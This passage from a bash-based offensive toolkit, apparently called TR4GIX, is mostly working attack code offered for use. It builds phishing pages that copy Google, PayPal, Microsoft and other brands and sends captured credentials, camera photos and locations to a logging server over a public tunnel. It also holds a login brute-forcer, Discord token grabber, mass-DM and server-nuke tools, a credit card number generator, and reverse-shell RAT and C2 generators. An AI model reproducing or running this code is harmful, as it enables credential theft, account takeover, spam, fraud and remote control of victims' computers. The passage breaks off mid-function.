  google)    echo 'Sign in|Use your Google Account|Next|#1a73e8|Google|#fff|#202124|1|https://myaccount.google.com' ;;
  microsoft) echo 'Sign in|to continue to Microsoft|Sign in|#0067b8|Microsoft|#fff|#111|1|https://login.microsoftonline.com' ;;
  paypal)    echo 'Log in to PayPal|Secure payments, made simple|Log in|#0070ba|PayPal|#f5f7fa|#003087|1|https://www.paypal.com' ;;
  netflix)   echo 'Sign in|Watch anywhere. Cancel anytime.|Sign in|#e50914|NETFLIX|#000|#fff|0|https://www.netflix.com' ;;
  facebook)  echo 'Log in to Facebook|Connect with friends and the world|Log in|#1877f2|facebook|#fff|#111|1|https://www.facebook.com' ;;
  apple)     echo 'Sign in to Apple ID|Manage your account|Continue|#000|&#63743;|#000|#fff|0|https://appleid.apple.com' ;;
esac; }

write_catcher(){ cat > "$PH/catch.py" <<'PY'
import http.server, socketserver, datetime, sys, os, json, base64, urllib.parse
PORT, DD, REDIR = sys.argv[1], sys.argv[2], sys.argv[3]
C = lambda s: f"\033[{s}m"
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(s, *a, **k): super().__init__(*a, directory=DD, **k)
    def _ip(s):
        return s.headers.get('X-Forwarded-For', s.client_address[0]).split(',')[0].strip()
    def _emit(s, kind, data, ip):
        ts = datetime.datetime.now().strftime('%H:%M:%S')
        col = {'credentials':'1;32','device':'1;36','photo':'1;35','location':'1;33',
               'geo_denied':'1;31','camera_denied':'1;31','notifications':'1;34',
               'left_page':'2;37'}.get(kind,'1;37')
        print(f"\n{C(col)}┌─ {kind.upper()} ─ {ts} ─ {ip}{C(0)}", flush=True)
        for k, v in data.items():
            if v in (None, '', '{}', '[]'): continue
            print(f"  {C('2')}{k}:{C(0)} {v}", flush=True)
        if kind == 'location':
            print(f"  {C('2')}maps:{C(0)} https://maps.google.com/?q={data.get('lat')},{data.get('lon')}", flush=True)
        print(f"{C(col)}└{'─'*46}{C(0)}", flush=True)
    def do_POST(s):
        n = int(s.headers.get('Content-Length', 0) or 0)
        raw = s.rfile.read(n)
        ip = s._ip(); ct = s.headers.get('Content-Type', '')
        kind = 'credentials'; data = {}
        if 'json' in ct:
            try: data = json.loads(raw.decode('utf-8', 'ignore'))
            except Exception: data = {}
            kind = data.pop('_kind', 'device')
        else:
            q = urllib.parse.parse_qs(raw.decode('utf-8', 'ignore'))
            data = {k: v[0] for k, v in q.items()}
            kind = data.pop('_kind', 'credentials')
        if kind == 'photo':
            b64 = data.pop('photo', '')
            if ',' in b64: b64 = b64.split(',', 1)[1]
            fn = f"photo_{datetime.datetime.now():%H%M%S}.jpg"
            try:
                open(os.path.join(DD, fn), 'wb').write(base64.b64decode(b64))
                data['saved'] = os.path.join(DD, fn)
            except Exception as e: data['saved'] = f"err {e}"
        s._emit(kind, data, ip)
        s.send_response(200); s.send_header('Content-Type', 'application/json')
        s.send_header('Access-Control-Allow-Origin', '*'); s.end_headers()
        s.wfile.write(b'{"ok":1}')
        if kind == 'credentials' and REDIR:
            s.send_response if False else None
    def do_GET(s):
        if s.path.startswith('/c'): return
        return super().do_GET()
    def log_message(s, *a): pass
socketserver.TCPServer.allow_reuse_address = True
print(f"\033[1;36m  listening on {PORT} · waiting for visits\033[0m", flush=True)
socketserver.TCPServer(("", int(PORT)), H).serve_forever()
PY
}

phish_brand_pick(){ local def; def=$(brand_def "$1"); [ -z "$def" ] && return 1
  local IFS='|'; set -- $def; unset IFS
  PH_BRAND="$1"; PH_DEF_REDIR="$9"
  phish_brand "$DIR" "$BRAND" "$1" "$2" "$3" "$4" "$5" "$6" "$7" "$8"; }

phish_start(){ local kind=$1 name=$2
  panel "phishing · $name"
  hint "page is served locally then exposed through a public https tunnel"
  [ -n "$PH_PID" ] && { warn "a server is already running — stop it first"; pause; return; }
  local port; port=$(ask "port [8080]" "example: 8080"); port=${port:-8080}
  local redir; redir=$(ask "redirect after submit" "example: https://www.tiktok.com"); [ -z "$redir" ] && redir="${PH_DEF_REDIR:-https://google.com}"
  DIR="$PH/run"; rm -rf "$DIR"; mkdir -p "$DIR"; write_catcher
  case $kind in
    cam)  phish_cam "$DIR" ;;
    geo)  phish_geo "$DIR" ;;
    perm) phish_perm "$DIR" ;;
    *)    BRAND=$kind; phish_brand_pick "$kind" || { bad "unknown brand"; pause; return; } ;;
  esac
  PH_CREDS="$LG/creds_${name}_$(date +%s).log"; : > "$PH_CREDS"
  $PY "$PH/catch.py" "$port" "$DIR" "$redir" >> "$PH_CREDS" 2>&1 & PH_PID=$!
  sleep 1
  ok "pid $PH_PID · http://127.0.0.1:$port"
  if have cloudflared; then
    cloudflared tunnel --url "http://127.0.0.1:$port" --no-autoupdate > "$LG/tunnel.log" 2>&1 & PH_TUN=$!
    sleep 8; local url; url=$(grep -oE 'https://[a-z0-9-]+\.trycloudflare\.com' "$LG/tunnel.log" | head -1)
    [ -n "$url" ] && ok "${G}PUBLIC $url${D}" || warn "tunnel failed — install cloudflared from [21] phish"
  else warn "cloudflared missing — camera and location need https"; fi
  info "log → $PH_CREDS"; sleep 2; phish_live; }

phish_stop(){ [ -n "$PH_PID" ] && kill "$PH_PID" 2>/dev/null; [ -n "$PH_TUN" ] && kill "$PH_TUN" 2>/dev/null
  PH_PID=""; PH_TUN=""; PH_WATCH=0; ok stopped; }

phish_live(){ [ -n "$PH_PID" ] || { warn "no server running"; pause; return; }
  PH_WATCH=1
  while [ "$PH_WATCH" = 1 ]; do
    panel "live captures"
    if [ -s "$PH_CREDS" ]; then tail -n 60 "$PH_CREDS"; else hint "waiting for the first visit…"; fi
    echo; hint "ctrl-c or q to go back · the server keeps running"
    local k; read -t 3 -r k 2>/dev/null || k=""
    [ "$k" = q ] && break
  done
  PH_WATCH=0; }

phish_show(){ panel "captured data"; [ -s "$PH_CREDS" ] || { warn "nothing captured yet"; pause; return; }
  sed 's/\x1b\[[0-9;]*m//g' "$PH_CREDS" | tail -n 80; pause; }

phish_custom(){ panel "custom page"
  hint "your own wording, brand colours and button"
  local t s b col lg bg fg lt
  t=$(ask "headline" "example: Confirm your account"); [ -z "$t" ] && return
  s=$(ask "subtitle" "example: to keep your access"); s=${s:-to continue}
  b=$(ask "button" "example: Continue"); b=${b:-Continue}
  col=$(ask "button colour" "example: #22c55e"); col=${col:-#22c55e}
  lg=$(ask "logo text" "blank = none"); bg=$(ask "background" "example: #0d1117"); bg=${bg:-#0d1117}
  fg=$(ask "text colour" "example: #fff"); fg=${fg:-#fff}
  lt=$(ask "light page? 0/1" "1 = white card on light background"); lt=${lt:-0}
  phish_brand "$DIR" custom "$t" "$s" "$b" "$col" "$lg" "$bg" "$fg" "$lt"
  PH_DEF_REDIR=""; }

phish_social(){ while :; do panel "phishing · social"
  hint "free-follower and free-currency lures convert best on mobile"
  item 1 "tiktok · free followers"; item 2 "instagram · free followers"; item 3 "discord · nitro gift"
  item 4 "roblox · free robux"; item 5 "steam · gift card"; item 6 "x · verified badge"; back
  prompt; read -r c
  case $c in 1)phish_start tiktok tiktok;;2)phish_start instagram instagram;;3)phish_start discord discord;;
   4)phish_start roblox roblox;;5)phish_start steam steam;;6)phish_start x twitter;;0)break;;esac; done; }

phish_classic(){ while :; do panel "phishing · logins"
  hint "plain sign-in pages · best when the target expects a login"
  item 1 "google"; item 2 "microsoft"; item 3 "paypal"; item 4 "netflix"; item 5 "facebook"; item 6 "apple"; back
  prompt; read -r c
  case $c in 1)phish_start google google;;2)phish_start microsoft microsoft;;3)phish_start paypal paypal;;
   4)phish_start netflix netflix;;5)phish_start facebook facebook;;6)phish_start apple apple;;0)break;;esac; done; }

menu_phish(){ while :; do panel phishing
  hint "every page grabs device, browser and network details on load · captures print live"
  item 1 "social / free followers"; item 2 "classic logins"
  item 3 "camera capture"; item 4 "location capture"
  item 5 "permissions combo"; item 6 "custom page"
  echo; item 7 "view captured"; item 8 "live view"; item 9 "stop server"; back
  prompt; read -r c
  case $c in
    1) phish_social;;
    2) phish_classic;;
    3) phish_start cam camera;;
    4) phish_start geo location;;
    5) phish_start perm permissions;;
    6) phish_custom; [ -n "$PH_BRAND" ] && phish_start custom custom;;
    7) phish_show;;
    8) phish_live;;
    9) phish_stop; pause;;
    0) break;;
  esac; done; }
  
# ================= BRUTE =================
bf_auto(){ panel "auto brute"
  hint "login page url · finds the form, builds a wordlist from the hostname"
  local u; u=$(ask url "example: https://mysite.com/login.php"); [ -z "$u" ] && return
  local h; h=$(printf '%s' "$u" | awk -F/ '{print $3}' | sed 's/:.*//'); dz_init "$h"
  local wl="$DZ/wordlist.txt" n=${h%%.*}
  { for y in 2024 2025 2026 123 1234 '!' '@'; do echo "${n}${y}"; echo "${y}${n}"; done; echo "$n"; cat "$WL/rockyou_mini.txt"; } | sort -u > "$wl"
  local f; f=$(CURL -sL -A "$(ua)" "$u" | $PY -c '
import sys,re
h=sys.stdin.read()
for f in re.findall(r"<form[\s\S]*?</form>",h,re.I):
    if re.search(r"type=[\"\x27]?password",f,re.I):
        a=re.search(r"action=[\"\x27]([^\"\x27]*)",f,re.I)
        p=re.search(r"<input[^>]*type=[\"\x27]?password[^>]*name=[\"\x27]([^\"\x27]+)",f,re.I)
        x=re.search(r"<input[^>]*name=[\"\x27]([^\"\x27]+)[^>]*type=[\"\x27]?(text|email)",f,re.I)
        if p and x: print((a.group(1) if a else ""),"|",x.group(1),"|",p.group(1));break')
  [ -z "$f" ] && { warn "no login form found on that page"; pause; return; }
  local a uf pf; a=$(printf '%s' "$f"|cut -d'|' -f1|tr -d ' '); uf=$(printf '%s' "$f"|cut -d'|' -f2|tr -d ' '); pf=$(printf '%s' "$f"|cut -d'|' -f3|tr -d ' ')
  [ -z "$a" ] && a="$u"; case "$a" in http*) ;; *) a="$(printf '%s' "$u"|sed -E 's#(https?://[^/]+).*#\1#')$a";; esac
  ok "form $a"; local us; us=$(ask "username (blank = admin/root)" "comma separated for several, e.g. admin,root")
  $PY - "$a" "$uf" "$pf" "$us" "$wl" "$THREADS" "$BUDGET" "$HITS" "$DZ/hits.txt" <<'PY'
import sys, threading, requests, random, string
from concurrent.futures import ThreadPoolExecutor
a,uf,pf,us,wl,th,bud,cap,out=sys.argv[1:10]; th,bud,cap=int(th),int(bud),int(cap)
users=[x.strip() for x in us.split(',') if x.strip()] or ["admin","root"]
pws=[l.rstrip('\n') for l in open(wl,errors='ignore') if l.strip()]
lk=threading.Lock(); lo=threading.local(); stop=threading.Event(); hits=[]; c=[0]
def S():
    if not hasattr(lo,"s"): lo.s=requests.Session()
    return lo.s
rnd="".join(random.choices(string.ascii_lowercase,k=10))
b=S().post(a,data={uf:rnd,pf:rnd},timeout=10); bl,bs=len(b.content),b.status_code
def one(j):
    u,p=j
    if stop.is_set(): return
    with lk:
        c[0]+=1
        if c[0]>bud: stop.set(); return
    try:
        r=S().post(a,data={uf:u,pf:p},timeout=10)
        if r.status_code!=bs or abs(len(r.content)-bl)>max(60,bl*0.1):
            with lk:
                hits.append(f"{u}:{p}"); print(f"\n  \033[1;32m[+]\033[0m {u}:{p}"); open(out,"a").write(f"{u}:{p}\n")
                if len(hits)>=cap: stop.set()
        else: print(f"\r  [-] {c[0]}/{bud}",end="",flush=True)
    except Exception: pass
try:
    with ThreadPoolExecutor(max_workers=th) as ex: list(ex.map(one,[(u,p) for u in users for p in pws]))
except KeyboardInterrupt: stop.set()
print(f"\n\n  {c[0]} requests · {len(hits)} hit(s)")
PY
  pause; }
bf_hash(){ panel "hash crack"; hint "hash plus wordlist · md5, sha1, sha256 and sha512 only"
  local h wl; h=$(ask hash "example: 5f4dcc3b5aa765d61d8327deb882cf99"); wl=$(ask wordlist "example: ~/tr4gix-mt/wordlists/rockyou_mini.txt"); [ -f "$wl" ] || { pause; return; }
  $PY - "$h" "$wl" <<'PY'
import hashlib,sys
h,wl=sys.argv[1].lower(),sys.argv[2]
a={32:hashlib.md5,40:hashlib.sha1,64:hashlib.sha256,128:hashlib.sha512}.get(len(h))
if not a: print("unknown"); sys.exit()
for w in open(wl,errors='ignore'):
    w=w.rstrip('\n')
    if a(w.encode()).hexdigest()==h: print(f"[+] {w}"); break
else: print("[-] not found")
PY
  pause; }
bf_ident(){ panel "hash id"; hint "paste the hash · identifies the algorithm from its shape"
  local h; h=$(ask hash "example: \$2y\$10\$..."); local n=${#h}
  case "$h" in \$2*\$*) ok bcrypt;; \$argon2*) ok argon2;; \$6\$*) ok sha512crypt;; \$5\$*) ok sha256crypt;;
   \$1\$*) ok md5crypt;; *) case $n in 32)ok MD5/NTLM;;40)ok SHA1;;64)ok SHA256;;128)ok SHA512;;*)warn unknown;;esac;; esac; pause; }
menu_brute(){ while :; do panel brute; hint "1 needs a login page · 2 and 3 work on hashes you already have"
  item 1 "auto form"; item 2 "hash crack"; item 3 "hash id"; back
  prompt; read -r c; case $c in 1)bf_auto;;2)bf_hash;;3)bf_ident;;0)break;;esac; done; }

# ================= WEB =================
w_tech(){ panel "tech detect"; hint "full url · reads server headers and body markers"
  local u; u=$(ask url "example: https://mysite.com"); [ -z "$u" ] && return
  CURL -sI -A "$(ua)" "$u" | grep -iE 'server|x-powered-by|via|x-generator|cf-ray' | sed 's/^/  /'
  CURL -s -A "$(ua)" "$u" | grep -oiE 'wp-content|drupal|joomla|shopify|react|vue|angular|laravel|django|next\.js' | sort -u | sed 's/^/  body: /'; pause; }
w_resp(){ panel response; hint "full url · status, time and size only"
  local u; u=$(ask url "example: https://mysite.com"); [ -z "$u" ] && return
  CURL -s -o /dev/null -w "  %{http_code} · %{time_total}s · %{size_download}b\n" -L "$u"; pause; }
w_jwt(){ panel jwt; hint "paste the whole token · header and payload are decoded locally"
  local t; t=$(ask token "example: eyJhbGciOi..."); $PY - "$t" <<'PY'
import sys, json, base64, datetime
t=sys.argv[1].split(".")
def d(p):
    p+="="*(-len(p)%4); return json.loads(base64.urlsafe_b64decode(p))
try:
    print("  header :", json.dumps(d(t[0])))
    pl=d(t[1]); print("  payload:", json.dumps(pl,indent=2))
    if "exp" in pl: print("  expires:", datetime.datetime.utcfromtimestamp(pl["exp"]))
except Exception as e: print("  bad:", e)
PY
  pause; }
w_cms(){ panel "cms audit"; hint "full url · checks common wordpress files and user enum"
  local u; u=$(ask url "example: https://mysite.com"); u=${u%/}; [ -z "$u" ] && return
  for p in readme.html license.txt wp-json/wp/v2/users xmlrpc.php wp-login.php CHANGELOG.txt; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u/$p"); [ "$c" = 200 ] && ok "$u/$p"; throttle; done
  CURL -s "$u/wp-json/wp/v2/users" | jq -r '.[]? | "  user \(.name)"' 2>/dev/null; pause; }
w_methods(){ panel "http methods"; hint "full url · flags any verb the server accepts"
  local u; u=$(ask url "example: https://mysite.com"); [ -z "$u" ] && return
  for m in GET OPTIONS PUT DELETE TRACE PATCH; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' -X "$m" "$u"); case $c in 200|201|204) ok "$m ($c)";; 405) info "$m blocked";; *) warn "$m $c";; esac; done; pause; }
w_cors(){ panel "cors check"; hint "full url · tests a foreign origin and looks for wildcard"
  local u; u=$(ask url "example: https://mysite.com/api"); [ -z "$u" ] && return
  local h; h=$(CURL -s -o /dev/null -D - -H "Origin: https://evil.tr4gix.com" "$u")
  echo "$h" | grep -i 'access-control' | sed 's/^/  /' || info "no CORS headers"
  echo "$h" | grep -qi 'allow-origin: \*' && bad wildcard; pause; }
w_redirect(){ panel "open redirect"; hint "full url · tries common redirect parameter names"
  local u; u=$(ask url "example: https://mysite.com/login?next=1"); [ -z "$u" ] && return
  for p in url redirect next return to dest; do
    CURL -s -o /dev/null -D - "$u" -G --data-urlencode "$p=https://evil.tr4gix.com" | grep -i '^location:' | grep -q 'evil.tr4gix' && ok "$p redirects"
  done; pause; }
w_backup(){ panel "backup brute"; hint "file url without extension · tries .bak .old .zip and friends"
  local u; u=$(ask url "example: https://mysite.com/config.php"); [ -z "$u" ] && return
  for s in .bak .old .backup .orig .save .swp '~' .zip .tar.gz .txt; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u$s"); [ "$c" = 200 ] && ok "$u$s"; throttle; done; pause; }
w_dir(){ panel "dir brute"; hint "base url · appends each wordlist line"
  local u wl; u=$(ask url "example: https://mysite.com"); wl=$(ask "wordlist [$WL/adpaths.txt]" "blank = built-in admin list"); wl=${wl:-$WL/adpaths.txt}
  while read -r d; do [ -z "$d" ] && continue; throttle
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u/$d"); case $c in 200|301|302|403) ok "[$c] $u/$d";; esac
  done < "$wl"; pause; }
menu_web(){ while :; do panel web; hint "every option wants a full url with https://"; cat <<EOF
$(item 1 "tech detect")     $(item 5 "dir brute")
$(item 2 "response")        $(item 6 "http methods")
$(item 3 "cms audit")       $(item 7 "cors check")
$(item 4 "jwt analyzer")    $(item 8 "open redirect")
$(item 9 "backup brute")
EOF
back; prompt; read -r c
case $c in 1)w_tech;;2)w_resp;;3)w_cms;;4)w_jwt;;5)w_dir;;6)w_methods;;7)w_cors;;8)w_redirect;;9)w_backup;;0)break;;esac; done; }

# ================= DISCORD =================
DAPI="https://discord.com/api/v9"
d_tokinfo(){ panel "token info"; hint "paste a user token · never share it afterwards"
  local t; t=$(ask token "example: MTA1Nj...")
  CURL -s -H "Authorization: $t" "$DAPI/users/@me" | jq -r '"  \(.username)#\(.discriminator) · \(.id)\n  \(.email) · 2fa:\(.mfa_enabled) · nitro:\(.premium_type)"' 2>/dev/null; pause; }
d_bulk(){ panel "bulk token check"; hint "text file, one token per line"
  local f; f=$(ask "token file" "example: ~/tokens.txt"); [ -f "$f" ] || { pause; return; }
  local o="$LOOT/tokens_valid_$(date +%s).txt"
  while read -r t; do [ -z "$t" ] && continue
    r=$(CURL -s -H "Authorization: $t" "$DAPI/users/@me")
    echo "$r" | jq -e '.username' >/dev/null 2>&1 && echo "$t | $(echo "$r"|jq -r '.username')#$(echo "$r"|jq -r '.discriminator')" | tee -a "$o"
  done < "$f"; ok "$(wc -l < "$o" 2>/dev/null || echo 0) valid"; pause; }
d_webhook(){ panel "webhook info"; hint "paste the webhook url · shows name and channel"
  local w; w=$(ask url "example: https://discord.com/api/webhooks/123/abc"); CURL -s "$w" | jq -r '"  \(.name) · ch \(.channel_id)"' 2>/dev/null; pause; }
d_webspam(){ panel "webhook spam"; hint "webhook url, then a message and a count"
  local w; w=$(ask url "example: https://discord.com/api/webhooks/123/abc"); local m; m=$(ask "msg [@everyone]" "example: hello"); m=${m:-@everyone}
  local n; n=$(ask "count [20]" "example: 20"); n=${n:-20}; local i
  for i in $(seq 1 "$n"); do CURL -s -o /dev/null -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$w"; printf "\r  %s/%s" "$i" "$n"; sleep 0.4; done; echo; ok done; pause; }
d_invite(){ panel invite; hint "invite code only · example: Kmtp9TuZnj"; local c; c=$(ask code "example: Kmtp9TuZnj")
  CURL -s "$DAPI/invites/$c?with_counts=true" | jq -r '"  \(.guild.name) · \(.approximate_member_count) members"' 2>/dev/null; pause; }
d_massdm(){ panel "mass dm"; hint "token plus message · first 20 members of your first server"
  local t; t=$(ask token "example: MTA1Nj..."); local m; m=$(ask message "example: join my server")
  local g; g=$(CURL -s -H "Authorization: $t" "$DAPI/users/@me/guilds" | jq -r '.[0].id')
  [ -z "$g" ] && { bad "no guild"; pause; return; }
  for id in $(CURL -s -H "Authorization: $t" "$DAPI/guilds/$g/members?limit=20" | jq -r '.[].user.id'); do
    ch=$(CURL -s -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"recipients\":[\"$id\"]}" "$DAPI/users/@me/channels" | jq -r '.id')
    [ "$ch" != null ] && CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$DAPI/channels/$ch/messages"
    printf "\r  %s" "$id"; sleep 1; done; echo; pause; }
d_disabler(){ panel "account disabler"; hint "token only · sets the account invisible"; local t; t=$(ask token "example: MTA1Nj...")
  CURL -s -o /dev/null -X PATCH -H "Authorization: $t" -H "Content-Type: application/json" -d '{"status":"invisible"}' "$DAPI/users/@me/settings"
  ok invisible; pause; }
d_cleardm(){ panel "clear DMs"; hint "token only · closes every 1:1 dm"; local t; t=$(ask token "example: MTA1Nj...")
  for id in $(CURL -s -H "Authorization: $t" "$DAPI/users/@me/channels" | jq -r '.[] | select(.type==1) | .id'); do
    CURL -s -o /dev/null -X DELETE -H "Authorization: $t" "$DAPI/channels/$id"; printf "\r  %s" "$id"; done; echo; ok closed; pause; }
d_nuke(){ panel "soft nuke"; hint "token only · renames your first 5 servers and adds a channel"; local t; t=$(ask token "example: MTA1Nj...")
  for g in $(CURL -s -H "Authorization: $t" "$DAPI/users/@me/guilds" | jq -r '.[].id' | head -5); do
    CURL -s -o /dev/null -X PATCH -H "Authorization: $t" -H "Content-Type: application/json" -d '{"name":"nuked by TR4GIX"}' "$DAPI/guilds/$g"
    CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d '{"name":"tr4gix","type":0}' "$DAPI/guilds/$g/channels"
    printf "\r  %s" "$g"; sleep 1; done; echo; ok done; pause; }
d_group(){ panel "group spammer"; hint "token, message, then comma separated user ids"
  local t; t=$(ask token "example: MTA1Nj..."); local m; m=$(ask message "example: hey")
  local ids; ids=$(ask "user ids (comma)" "example: 123456789,987654321"); local j; j=$(echo "$ids" | sed 's/,/","/g')
  ch=$(CURL -s -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"recipients\":[\"$j\"]}" "$DAPI/users/@me/channels" | jq -r '.id')
  [ "$ch" = null ] && { bad "create failed"; pause; return; }
  for i in $(seq 1 10); do CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$DAPI/channels/$ch/messages"; sleep 1; done; ok "10 sent"; pause; }
d_nitro(){ panel "nitro gen"; hint "random codes · not checked against discord"
  local n; n=$(ask "count [10]" "example: 10"); n=${n:-10}; local i
  for i in $(seq 1 "$n"); do echo "https://discord.gift/$(tr -dc 'A-Za-z0-9' < /dev/urandom | head -c 16)"; done | tee "$LOOT/nitro_$(date +%s).txt"; pause; }
d_grabber(){ panel "token grabber"; hint "writes a python file · runs locally on windows or linux"
  local w; w=$(cat "$HOOK"); [ -n "$w" ] && info "hook saved"
  local v; v=$(ask "webhook (blank = keep)" "example: https://discord.com/api/webhooks/123/abc"); [ -n "$v" ] && { w=$v; printf '%s' "$w" > "$HOOK"; }
  local o="$LOOT/grabber_$(date +%s).py"
  cat > "$o" <<PY
import os, re, json, glob, urllib.request
WH = "$w"
def find():
    out = []
    for base in [os.path.expandvars(r"%LOCALAPPDATA%\\\\Discord"), os.path.expanduser("~/.config/discord")]:
        for f in glob.glob(base + "/**/leveldb/*.ldb", recursive=True) + glob.glob(base + "/**/leveldb/*.log", recursive=True):
            try:
                d = open(f, "rb").read().decode("utf-8", "ignore")
                out += re.findall(r"[\w-]{24,28}\.[\w-]{6}\.[\w-]{27,38}", d)
            except Exception: pass
    return sorted(set(out))
t = find(); print("\n".join(t) or "none found")
if WH and t:
    body = json.dumps({"content": "**TR4GIX grabber** \`\`\`\n" + "\n".join(t) + "\n\`\`\`"})
    urllib.request.urlopen(urllib.request.Request(WH, body.encode(), {"Content-Type": "application/json"}))
    print("posted")
PY
  ok "$o"; local a; a=$(ask "run now? y/N" "y = execute the grabber here"); [ "$a" = y ] && $PY "$o"; pause; }
menu_discord(){ while :; do panel discord; hint "tokens look like MTA1Nj... · keep them private"; cat <<EOF
$(item 1 "token info")       $(item 6 "invite lookup")
$(item 2 "bulk token check") $(item 7 "mass DM")
$(item 3 "webhook info")     $(item 8 "account disabler")
$(item 4 "webhook spam")     $(item 9 "clear DMs")
$(item 5 "token nuke")       $(item 10 "group spammer")
$(item 11 "nitro gen")       $(item 12 "token grabber")
EOF
back; prompt; read -r c
case $c in 1)d_tokinfo;;2)d_bulk;;3)d_webhook;;4)d_webspam;;5)d_nuke;;6)d_invite;;7)d_massdm;;
 8)d_disabler;;9)d_cleardm;;10)d_group;;11)d_nitro;;12)d_grabber;;0)break;;esac; done; }

# ================= GENERATORS =================
g_cc(){ panel "cc gen"; hint "BIN is the first digits of the card · luhn valid"
  local b; b=$(ask "BIN [4]" "example: 457173"); b=${b:-4}; local n; n=$(ask "count [5]" "example: 5"); n=${n:-5}
  $PY - "$b" "$n" <<'PY'
import sys, random
b,n=sys.argv[1],int(sys.argv[2])
for _ in range(n):
    d=[int(c) for c in b]+[random.randint(0,9) for _ in range(15-len(b))]
    for i in range(len(d)-1,-1,-1):
        if (len(d)-i)%2==0:
            d[i]*=2
            if d[i]>9: d[i]-=9
    print("  "+"".join(map(str,d))+"%d"%((-sum(d))%10))
PY
  pause; }
g_gift(){ panel "giftcard gen"; hint "random 16 character codes"
  local n; n=$(ask "count [5]" "example: 5"); n=${n:-5}; local i
  for i in $(seq 1 "$n"); do echo "  $(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)"; done; pause; }
g_wallet(){ panel "wallet gen"; hint "random shaped btc and eth addresses · no keys"; $PY - <<'PY'
import random
b="123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
print("  BTC:", "1"+"".join(random.choices(b,k=33)))
print("  ETH: 0x"+"".join(random.choices("0123456789abcdef",k=40)))
PY
  pause; }
g_ascii(){ panel "ascii art"; hint "letters and digits only"
  local w; w=$(ask text "example: TR4GIX"); $PY - "$w" <<'PY'
import sys
F={'A':"█▀█\n█▀█\n▀ ▀",'B':"█▀▄\n█▀▄\n▀ ▀",'C':"█▀▀\n█  \n▀▀▀",'D':"█▀▄\n█ █\n▀▀ ",
'E':"█▀▀\n█▀▀\n▀▀▀",'F':"█▀▀\n█▀▀\n▀  ",'G':"█▀▀\n█ █\n▀▀▀",'H':"█ █\n█▀█\n▀ ▀",'I':"█\n█\n▀",
'J':"  █\n  █\n▀▀ ",'K':"█ █\n█▀▄\n▀ ▀",'L':"█  \n█  \n▀▀▀",'M':"█▄█\n█ █\n▀ ▀",'N':"█▄ █\n█ ▀█\n▀  ▀",
'O':"█▀█\n█ █\n▀▀▀",'P':"█▀█\n█▀▀\n▀  ",'Q':"█▀█\n█ █\n▀▀█",'R':"█▀█\n█▀▄\n▀ ▀",'S':"█▀▀\n▀▀█\n▀▀▀",
'T':"▀█▀\n █ \n ▀ ",'U':"█ █\n█ █\n▀▀▀",'V':"█ █\n█ █\n ▀ ",'W':"█ █\n█▄█\n▀ ▀",'X':"█ █\n ▀ \n█ █",
'Y':"█ █\n ▀ \n ▀ ",'Z':"▀▀█\n ▀█\n▀▀▀"}
w=sys.argv[1].upper(); r=["","",""]
for ch in w:
    if ch in F:
        for i,l in enumerate(F[ch].split("\n")): r[i]+=l+" "
    else:
        for i in range(3): r[i]+="  "
print("\n".join("  "+x for x in r))
PY
  pause; }
g_img2ascii(){ panel "image → ascii"; hint "path to a local image"
  local f; f=$(ask image "example: ~/Pictures/cat.jpg"); [ -f "$f" ] || { pause; return; }
  $PY -c "import PIL" 2>/dev/null || $PY -m pip install pillow -q
  $PY - "$f" <<'PY'
import sys
from PIL import Image
im=Image.open(sys.argv[1]).convert("L"); w=100; h=int(im.height/im.width*w*0.45)
im=im.resize((w,h)); ch=" .:-=+*#%@"
for y in range(h): print("".join(ch[min(len(ch)-1,im.getpixel((x,y))*len(ch)//256)] for x in range(w)))
PY
  pause; }
g_txt2img(){ panel "text → image"; hint "text is drawn onto a 900x120 png"
  local t; t=$(ask text "example: TR4GIX"); local o="$LOOT/text_$(date +%s).png"
  $PY -c "import PIL" 2>/dev/null || $PY -m pip install pillow -q
  $PY - "$t" "$o" <<'PY'
import sys
from PIL import Image, ImageDraw
im=Image.new("RGB",(900,120),"#0d1117"); ImageDraw.Draw(im).text((24,44),sys.argv[1],fill="#ff2e88")
im.save(sys.argv[2]); print("  "+sys.argv[2])
PY
  pause; }
g_rat(){ panel "python rat"; hint "LHOST = your ip as the victim sees it · LPORT = listening port"
  local ip port; ip=$(ask LHOST "example: 192.168.1.20"); port=$(ask "LPORT [4444]" "example: 4444"); port=${port:-4444}
  local o="$LOOT/rat_$(date +%s).py"
  printf 'import socket, subprocess, os\ns=socket.socket(); s.connect(("%s", %s))\nos.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)\nsubprocess.call(["/bin/sh","-i"])\n' "$ip" "$port" > "$o"
  ok "$o"; info "listen with: nc -lvnp $port"; pause; }
g_c2(){ panel "c2 pair"; hint "generates a server and an agent that reconnect on drop"
  local ip port; ip=$(ask LHOST "example: 192.168.1.20"); port=$(ask "LPORT [9001]" "example: 9001"); port=${port:-9001}
  local s="$LOOT/c2_server_$(date +%s).py" a="$LOOT/c2_agent_$(date +%s).py"
  cat > "$s" <<PY
import socket
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",$port)); s.listen(1); print("listening $port")
c,addr=s.accept(); print("from",addr)
while True:
    cmd=input("c2> "); c.send(cmd.encode()); print(c.recv(8192).decode("utf-8","ignore"))
PY
  cat > "$a" <<PY
import socket, subprocess
while True:
    try:
        s=socket.socket(); s.connect(("$ip",$port))
        while True:
            c=s.recv(4096).decode()
            if not c: break
            s.send(subprocess.getoutput(c).encode())
    except Exception: pass
PY
  ok "$s"; ok "$a"; pause; }
g_exe2py(){ panel "exe → py"; hint "path to a pyinstaller exe · needs pyinstxtractor"
